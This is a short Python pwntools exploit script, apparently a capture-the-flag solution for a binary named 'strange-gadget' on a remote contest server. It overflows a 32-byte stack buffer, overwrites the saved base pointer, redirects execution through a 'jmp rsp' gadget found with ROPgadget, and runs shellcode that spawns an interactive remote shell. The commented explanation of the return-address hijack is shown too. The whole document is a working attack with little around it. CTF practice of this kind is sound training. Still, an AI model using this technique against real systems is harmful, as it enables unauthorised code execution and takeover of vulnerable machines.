from pwn import *

# 1. Setup Environment
context.update(arch='amd64', os='linux')

HOST = 'svtctf.m0lecon.it'
PORT = 13482

io = remote(HOST, PORT)

shellcode = asm(shellcraft.sh())

jmp_rsp = p64(0x40118d) # 0x000000000040118d : jmp rsp obtained with 
                        # ROPgadget --binary strange-gadget --depth 12 > gadgets.txt

# 5. Build Payload
payload = b"A" * 32          # Fill the buffer
payload += b"B" * 8          # Overwrite RBP
payload += jmp_rsp           # When the function FUN_00401192 hits the ret instruction, it pops your gadget address into RIP
                             # the ret instruction inside the function which is running will tell to load the higher value after the base pointer into the RIP
                             # and add 8 bytes to the stack pointer. 
                             # obviously the base pointer is corrupeted with 8 bytes set to the value B
payload += shellcode   

# 5. Send and Interacting
print(io.recv(timeout=2).decode())
io.sendline(payload)
io.interactive()